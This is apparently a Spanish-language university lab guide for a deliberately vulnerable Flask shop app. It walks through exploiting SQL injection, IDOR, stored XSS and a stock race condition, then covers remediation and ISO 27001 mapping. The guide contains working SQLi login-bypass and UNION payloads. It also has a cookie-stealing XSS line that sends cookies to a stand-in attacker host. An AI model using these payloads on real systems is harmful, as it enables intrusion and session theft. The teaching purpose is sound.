# Guía del Laboratorio — Parte 2 (Puntos 5 al 8)
### PetMarket Perú · Seguridad de Sistemas 2026-1

Entorno de laboratorio construido desde cero (Flask + SQLite). Contiene **4 vulnerabilidades
del OWASP Top 10 (2021)**:

| #  | Vulnerabilidad                     | OWASP Top 10                      | WSTG          | Riesgo (Parte 1) |
| -- | ------------------------------------ | ----------------------------------- | ------------- | ----------------- |
| V1 | SQL Injection                        | A03:2021 – Injection               | WSTG-INPV-05  | Riesgo 1          |
| V2 | IDOR (Broken Access Control)         | A01:2021 – Broken Access Control   | WSTG-ATHZ-04  | Riesgo 2          |
| V3 | Cross-Site Scripting (Stored XSS)    | A03:2021 – Injection               | WSTG-INPV-02  | Riesgo 3          |
| V4 | Race Condition / TOCTOU (CWE-362)    | A04:2021 – Insecure Design          | WSTG-BUSL-03* | Riesgo 4          |

> \* El WSTG vigente (v4.2/estable) no tiene un test ID dedicado a "race conditions" como
> sí tenía OTGv3 (`OWASP-AT-010 – Testing for Race Conditions`; ver
> [issue OWASP/wstg#571](https://github.com/OWASP/wstg/issues/571), donde el propio equipo
> de OWASP confirma que ese contenido se perdió al migrar de OTGv3 al WSTG actual). El más
> cercano documentado hoy es **WSTG-BUSL-03 (Test Integrity Checks)**, dentro de Business
> Logic Testing. Se usa como referencia por ser la más próxima oficial — acláralo así en el
> informe para no citar un ID que en realidad no existe en la guía vigente.

> ⚖️ **Ética:** entorno 100% local, datos sintéticos, atacas solo TU propia app de laboratorio.

---

## 1. Cómo levantar la aplicación

```bash
# (una sola vez) instalar dependencias
cd lab
pip install -r requirements.txt

# MODO VULNERABLE  (para capturas "ANTES")
python app.py
#   -> http://127.0.0.1:5000   banner ROJO "MODO: VULNERABLE"

# MODO REMEDIADO   (para capturas "DESPUÉS")  -- en PowerShell:
$env:SECURE_MODE=1 ; python app.py
#   -> banner VERDE "MODO: REMEDIADO"   (en Git Bash: SECURE_MODE=1 python app.py)
```

La base de datos `petmarket.db` se crea sola la primera vez con datos sintéticos.

> ⚠️ Si ya tenías `petmarket.db` de una corrida anterior, bórrala antes de volver a
> levantar la app para que se regenere con el esquema actual: `rm petmarket.db` (o
> `del petmarket.db` en Windows).

**Cuentas de prueba:**

| Usuario | Contraseña | Rol     | user_id |
| ------- | ----------- | ------- | ------- |
| ana     | Ana123!     | cliente | 1       |
| luis    | Luis123!    | cliente | 2       |
| paolo   | Paolo123!   | cliente | 3       |
| admin   | Adm1nPet!   | admin   | 4       |

**Configurar Burp:** navegador con proxy `127.0.0.1:8080`, Burp interceptando. Todas las
peticiones quedan en *HTTP history* (evidencia).

**Para V4 (race condition)** necesitas además el paquete `requests` (solo para el script
de ataque, no lo usa la app):
```bash
pip install requests
```

---

## 2. Las pruebas WSTG a ejecutar

El enunciado pide **6 pruebas del WSTG**; con la tercera vulnerabilidad se agrega una
prueba adicional (7 en total, cubriendo con margen el mínimo pedido):

| # | Código WSTG   | Prueba                                                | Resultado esperado                |
| - | ------------- | ------------------------------------------------------ | ---------------------------------- |
| 1 | WSTG-INFO-02  | Fingerprint del servidor (cabecera `Server: Werkzeug`) | Informativo                        |
| 2 | WSTG-ATHN-04  | Bypass del esquema de autenticación                    | **VULNERABLE** → login SQLi        |
| 3 | WSTG-INPV-05  | Testing for SQL Injection (búsqueda)                   | **VULNERABLE** → UNION             |
| 4 | WSTG-ERRH-01  | Manejo inadecuado de errores (error SQL expuesto)      | **VULNERABLE**                     |
| 5 | WSTG-ATHZ-04  | Testing for IDOR                                       | **VULNERABLE** → /order/N          |
| 6 | WSTG-ATHZ-02  | Bypass del esquema de autorización                     | **VULNERABLE** (mismo IDOR)        |
| 7 | WSTG-INPV-02  | Testing for Stored XSS                                 | **VULNERABLE** → dirección de pedido |
| 8 | WSTG-BUSL-03  | Test Integrity Checks (race condition / TOCTOU)        | **VULNERABLE** → overselling de stock |

Las pruebas 2, 3 y 4 confirman **V1 (SQLi)**; las pruebas 5 y 6 confirman **V2 (IDOR)**;
la prueba 7 confirma **V3 (XSS almacenado)**; la prueba 8 confirma **V4 (race condition)**.

---

## 3. Explotación — Vulnerabilidad 1: SQL Injection (A03)

### 3.1 Bypass de login (WSTG-ATHN-04)

1. Ve a `http://127.0.0.1:5000/login`.
2. Usuario: `admin' -- ` (con espacio al final)  ·  Contraseña: cualquier cosa (`x`).
3. Entras como **admin** SIN saber la contraseña.

**Por qué funciona** — la consulta vulnerable es:

```sql
SELECT * FROM users WHERE username = 'admin' -- ' AND password = 'x'
```

El `--` comenta la verificación de contraseña.

> Variante para Burp Repeater: intercepta el POST `/login` y prueba
> `username=' OR '1'='1' -- `.

### 3.2 Extracción de datos vía UNION (WSTG-INPV-05)

1. Inicia sesión normal como `ana / Ana123!`.
2. En el buscador de productos escribe:
   ```
   zzz%' UNION SELECT id,username,password,role FROM users --
   ```
3. La tabla de "productos" ahora lista **usuarios y contraseñas** de la BD.

**Por qué funciona** — la búsqueda concatena la entrada:

```sql
SELECT id,name,category,price FROM products WHERE name LIKE '%zzz%' UNION SELECT id,username,password,role FROM users -- %'
```

### 3.3 Error SQL expuesto (WSTG-ERRH-01)

1. En el buscador escribe una comilla simple: `'`
2. La app devuelve el **error interno de SQL** (`Error SQL: ...`), confirmando la inyección
   y filtrando detalle de la consulta.

---

## 4. Explotación — Vulnerabilidad 2: IDOR (A01)

### 4.1 Acceso a pedidos de otros usuarios (WSTG-ATHZ-04 / ATHZ-02)

1. Inicia sesión como `ana / Ana123!` (es la dueña de los pedidos 1 y 2).
2. Entra a "Mis pedidos" → "Ver detalle". La URL es `http://127.0.0.1:5000/order/1`.
3. **Cambia el id** en la URL a `/order/3`.
4. Verás el pedido de **luis** (dirección "Jr. Lima 456, Miraflores") aunque NO es tuyo.
5. Prueba `/order/5` → pedido de la cuenta **admin**.

**Por qué funciona** — la consulta no valida el dueño del recurso:

```sql
SELECT * FROM orders WHERE id = 3     -- nunca comprueba user_id
```

> En Burp: envía `GET /order/1` a **Repeater** e itera el número (1,2,3,4,5). Cada id
> distinto a tus pedidos que devuelva 200 con datos ajenos = IDOR confirmado.
> (Opcional: usa **Intruder** con payload numérico 1–10 para enumerar todos los pedidos.)

---

## 5. Explotación — Vulnerabilidad 3: Cross-Site Scripting almacenado (A03)

### 5.1 Inyección del payload (WSTG-INPV-02)

La app original solo trae pedidos precargados en la base de datos; para este laboratorio
se agregó la ruta `/order/new`, que permite crear un pedido nuevo y así insertar el
payload de XSS en el campo **dirección de envío**, exactamente como lo haría un cliente
real al hacer una compra.

1. Inicia sesión como `ana / Ana123!`.
2. Ve a `http://127.0.0.1:5000/order/new`.
3. Llena el formulario:
   - **Producto:** `Test XSS`
   - **Cantidad:** `1`
   - **Dirección de envío:**
     ```html
     <script>alert(document.cookie)</script>
     ```
4. Haz clic en **Crear pedido**.
5. Ve a "Mis pedidos" → abre el detalle del pedido recién creado.
6. Se ejecuta un **cuadro de alerta (`alert`) del navegador mostrando la cookie de
   sesión** — el script quedó ALMACENADO en la base de datos y se ejecuta cada vez que
   cualquiera (incluido otro usuario, si viera ese pedido) abre esa página.

**Por qué funciona** — el template renderiza el campo `address` con el filtro `|safe`
de Jinja2, que desactiva el autoescape:

```jinja2
{{ row['address']|safe }}
```

Esto le dice al motor de plantillas "confía en este contenido, insértalo tal cual en el
HTML". Como `address` viene directo del usuario sin sanitizar, cualquier `<script>` que
se guarde ahí se ejecuta en el navegador de quien vea el pedido.

> 💣 **Payload más realista para el informe (robo de cookie):**
> ```html
> <script>fetch('https://ejemplo-atacante.test/log?c='+document.cookie)</script>
> ```
> No lo ejecutes contra nada fuera de tu entorno local — solo úsalo como referencia
> textual en el informe, mencionando que así se explotaría en un ataque real
> (exfiltración de sesión hacia un servidor del atacante).

> En Burp: el POST a `/order/new` con el payload en `address` queda en *HTTP history*.
> Esa es tu evidencia de que el payload viajó como dato del formulario.

---

## 6. Explotación — Vulnerabilidad 4: Race Condition / TOCTOU (A04, CWE-362)

### 6.1 Por qué un solo navegador no alcanza

A diferencia de V1, V2 y V3, esta vulnerabilidad **no se puede demostrar haciendo clic
manualmente**: necesitas varias peticiones golpeando el servidor *al mismo tiempo* para
ganar la ventana de carrera entre el `SELECT` del stock y el `UPDATE` que lo descuenta.
Por eso el laboratorio incluye un script (`race_test.py`) que dispara peticiones
concurrentes usando la misma sesión autenticada.

### 6.2 Preparar el ataque (WSTG-BUSL-03)

1. Levanta la app en **modo VULNERABLE**: `python app.py`.
2. Anota el stock inicial de un producto con pocas unidades, por ejemplo
   **"Arena Sanitaria 10kg"** (`id=3`, `stock=30` en los datos sintéticos). Puedes verlo
   en `http://127.0.0.1:5000/products`.
3. En otra terminal, ejecuta el script de ataque:
   ```bash
   python race_test.py
   ```
   El script inicia sesión como `ana`, y dispara **40 peticiones POST concurrentes** a
   `/buy/3`, cada una pidiendo 1 unidad — más peticiones que el stock disponible.
4. El script imprime cuántas de esas 40 peticiones fueron "exitosas". Si el número de
   compras exitosas es mayor a lo que el stock inicial permitía, ya hay evidencia de
   overselling.
5. **Confirma en la UI:** recarga `http://127.0.0.1:5000/products` y compara el stock
   final contra `stock_inicial - unidades_realmente_disponibles`. En modo vulnerable, es
   común ver el stock en **negativo** o ver que se "vendieron" más unidades de las 30
   que existían — ambos son señales inequívocas de la condición de carrera.

**Por qué funciona** — la ruta vulnerable hace *check-then-act* sin atomicidad:

```python
row = db.execute("SELECT stock FROM products WHERE id = ?", (product_id,)).fetchone()
if row["stock"] >= quantity:
    time.sleep(0.4)                        # <- ventana de carrera
    nuevo_stock = row["stock"] - quantity
    db.execute("UPDATE products SET stock = ? WHERE id = ?", (nuevo_stock, product_id))
```

Cuando 40 hilos ejecutan el `SELECT` casi al mismo tiempo, **todos leen el mismo stock
"disponible"** (ej. 30) antes de que ninguno haya alcanzado a escribir el `UPDATE`. Cada
hilo cree, de forma independiente, que hay stock suficiente, y los 40 completan la
"compra" — vendiendo unidades que no existen.

> En Burp: puedes lograr el mismo efecto con **Turbo Intruder** o **Intruder** en modo
> "concurrent connections", apuntando al POST `/buy/3` con el mismo header `Cookie` de
> sesión en todas las peticiones. Documenta el HTTP history como evidencia adicional.

### 6.3 Impacto de negocio

Esto no es solo un "bug técnico": en un e-commerce real, una condición de carrera en el
carrito/checkout permite a un atacante **comprar más unidades de las que existen en
inventario** (overselling), lo que se traduce en pedidos que la empresa no puede cumplir,
pérdida de confianza del cliente y, en variantes más graves de este mismo patrón (p. ej.
aplicado a un saldo de billetera o cupón de un solo uso), en **fraude financiero directo**
mediante doble gasto (double-spending).

---

## 7. Remediación + qué capturar (ANTES / DESPUÉS)

> 🔑 Truco para el informe: levanta la app en **modo VULNERABLE** y captura el ataque
> funcionando ("ANTES"). Luego reinicia con `SECURE_MODE=1` (banner VERDE) y repite el
> MISMO ataque: ahora falla. Esa es tu evidencia "DESPUÉS".

### V1 — SQL Injection → Consultas parametrizadas

|                      | Código                                                                     |
| -------------------- | --------------------------------------------------------------------------- |
| **Vulnerable** | `query = "... WHERE username='%s' ..." % username` (concatenación)       |
| **Remediado**  | `db.execute("... WHERE username=? AND password=?", (username, password))` |

La remediación usa **consultas parametrizadas** (prepared statements): la entrada del
usuario viaja como dato, nunca como código SQL.

**📸 Capturas a tomar:**

- **ANTES-1:** login con `admin' -- ` entrando como admin (banner ROJO).
- **ANTES-2:** buscador mostrando usuarios/contraseñas vía UNION (banner ROJO).
- **ANTES-3:** error SQL expuesto al escribir `'`.
- **DESPUÉS-1:** mismo `admin' -- ` → "Credenciales inválidas" (banner VERDE).
- **DESPUÉS-2:** mismo UNION → "Sin resultados" (banner VERDE).
- **CÓDIGO:** captura de `app.py` mostrando rama vulnerable vs rama `SECURE_MODE` (líneas comentadas `===== VULNERABLE =====` / `===== REMEDIADO =====`).

### V2 — IDOR → Control de acceso a nivel de objeto

|                      | Código                                                                              |
| -------------------- | ------------------------------------------------------------------------------------ |
| **Vulnerable** | `SELECT * FROM orders WHERE id = ?` (solo el id)                                   |
| **Remediado**  | `SELECT * FROM orders WHERE id = ? AND user_id = ?` (valida dueño) + check de rol |

La remediación añade **autorización a nivel de objeto** (BOLA): el recurso solo se entrega
si pertenece al usuario autenticado (o si es admin).

**📸 Capturas a tomar:**

- **ANTES:** como `ana`, abrir `/order/3` y ver el pedido de `luis` (banner ROJO).
- **DESPUÉS:** como `ana`, abrir `/order/3` → **403 "No tienes permiso"** (banner VERDE).
- **DESPUÉS-control:** como `ana`, `/order/1` (tuyo) sigue funcionando = no rompimos la app.
- **CÓDIGO:** captura de la función `order_detail` mostrando ambas ramas.

### V3 — XSS almacenado → Escapado de salida (output encoding)

|                      | Código                                                                              |
| -------------------- | ------------------------------------------------------------------------------------ |
| **Vulnerable** | `{{ row['address']\|safe }}` en el template (desactiva el autoescape de Jinja2)     |
| **Remediado**  | `{{ row['address'] }}` (sin `\|safe`): Jinja2 autoescapa por defecto                |

La remediación **no cambia una sola línea de Python** — se elimina el filtro `|safe` del
template. Esto es intencional para el informe: demuestra que la causa raíz del XSS no
estaba en la consulta ni en el guardado del dato (que siempre usó parámetros `?`), sino
en cómo se **renderizaba** ese dato en el HTML.

**📸 Capturas a tomar:**

- **ANTES:** crear un pedido con `<script>alert(document.cookie)</script>` en la
  dirección → al abrir el detalle, se ejecuta el `alert()` (banner ROJO).
- **DESPUÉS:** mismo payload → el detalle del pedido muestra el texto literal
  `<script>alert(document.cookie)</script>` en pantalla, SIN ejecutarse (banner VERDE).
- **CÓDIGO:** captura de `order_detail.html` mostrando la línea con `|safe` (vulnerable)
  vs sin `|safe` (remediado).
- **Opcional (Burp):** captura del POST a `/order/new` en HTTP history mostrando el
  payload viajando en el body del formulario.

### V4 — Race Condition (TOCTOU) → Operación atómica

|                      | Código                                                                                          |
| -------------------- | -------------------------------------------------------------------------------------------------- |
| **Vulnerable** | `SELECT stock ...` luego (con delay) `UPDATE products SET stock = ? WHERE id = ?` — dos pasos separados |
| **Remediado**  | `UPDATE products SET stock = stock - ? WHERE id = ? AND stock >= ?` — un solo paso atómico          |

La remediación elimina la ventana de tiempo entre "verificar" y "actuar": SQLite garantiza
que un `UPDATE` es atómico, así que la condición `stock >= ?` se evalúa y aplica en la
MISMA operación, sin que otra petición concurrente pueda colarse en el medio. Además, se
revisa `cur.rowcount` para saber si la compra realmente se aplicó (si da 0, no había stock
suficiente y NO se descontó nada).

**📸 Capturas a tomar:**

- **ANTES:** salida de `race_test.py` mostrando más compras "exitosas" que el stock
  inicial, y el stock final en `/products` en negativo o inconsistente (banner ROJO).
- **DESPUÉS:** mismo script contra `SECURE_MODE=1` → el número de compras exitosas nunca
  excede el stock real, y el stock final nunca queda negativo (banner VERDE).
- **CÓDIGO:** captura de la función `buy()` en `app.py` mostrando ambas ramas
  (`===== VULNERABLE =====` con `SELECT` + `time.sleep` + `UPDATE`, vs
  `===== REMEDIADO =====` con el `UPDATE` condicionado en una sola sentencia).

---

## 8. Mapeo a ISO/IEC 27001:2022 — Anexo A (Punto 7)

| Vuln    | Control implementado                                          | Controles Anexo A (ISO 27001:2022)                                                                                                                          |
| ------- | ---------------------------------------------------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| V1 SQLi | Consultas parametrizadas / validación de entrada                | **A.8.28** Codificación segura · **A.8.29** Pruebas de seguridad en desarrollo · **A.8.26** Requisitos de seguridad de aplicaciones                        |
| V2 IDOR | Autorización a nivel de objeto (BOLA) / mínimo privilegio       | **A.8.3** Restricción de acceso a la información · **A.5.15** Control de acceso · **A.8.2** Derechos de acceso privilegiado                                |
| V3 XSS  | Escapado de salida (autoescape) / codificación segura de salida | **A.8.28** Codificación segura · **A.8.26** Requisitos de seguridad de aplicaciones · **A.8.29** Pruebas de seguridad en desarrollo                        |
| V3 (complemento) | Cookie de sesión con flag `HttpOnly` (mitiga robo de sesión aunque exista un XSS) | **A.8.24** Uso de criptografía · **A.5.15** Control de acceso                                                                            |
| V4 Race Condition | Operación atómica (`UPDATE` condicionado) que elimina la ventana check-then-act    | **A.8.28** Codificación segura · **A.8.26** Requisitos de seguridad de aplicaciones · **A.8.29** Pruebas de seguridad en desarrollo (incluye pruebas de concurrencia) |
| V4 (complemento)  | Diseño seguro de flujos transaccionales / modelado de amenazas de lógica de negocio | **A.8.27** Principios de ingeniería de sistemas seguros · **A.5.8** Seguridad de la información en la gestión de proyectos |
| Todas   | Manejo seguro de errores / registro                              | **A.8.15** Registro (logging) · **A.8.16** Actividades de monitoreo                                                                                            |

> Estos son los nombres de los controles del Anexo A de la ISO/IEC 27001:2022. En el informe
> explica en 1–2 líneas cómo cada control se cumple con la remediación aplicada.
>
> **Nota sobre V1 y V3:** ambas caen bajo la misma categoría OWASP (A03:2021 – Injection),
> pero representan mecanismos de explotación y remediación distintos (inyección de código
> SQL en el servidor vs. inyección de código HTML/JS en el navegador de la víctima). Vale
> la pena explicar esa diferencia en el punto 5 del informe para mostrar comprensión real
> de la categoría, no solo del ejemplo puntual.
>
> **Nota sobre V4:** a diferencia de V1-V3, la causa raíz no es "falta de validación de
> entrada" sino un **defecto de diseño concurrente** — por eso se clasifica bajo
> A04:2021-Insecure Design y no bajo A03-Injection. Es buen material para el punto 5 del
> informe: muestra que no todas las vulnerabilidades se arreglan "limpiando el input".

---

## 9. Estructura para el informe (puntos 5–8)

- **Punto 5 (Explicar 4 vulns):** secciones 3, 4, 5 y 6 de esta guía (causa raíz + impacto de cada una).
- **Punto 6 (Explotar):** capturas "ANTES" + historial de Burp (incluye el POST a
  `/order/new` para V3, y la salida de `race_test.py` para V4).
- **Punto 7 (Remediar + ISO):** capturas "DESPUÉS" + tabla de la sección 8.
- **Punto 8 (Conclusiones):** lecciones aprendidas (validación de entradas, escapado de
  salida, principio de mínimo privilegio, defensa en profundidad — p. ej. `HttpOnly` como
  segunda capa aunque se corrija el XSS —, atomicidad en operaciones concurrentes, e
  importancia del pentesting periódico incluyendo pruebas de carga/concurrencia).
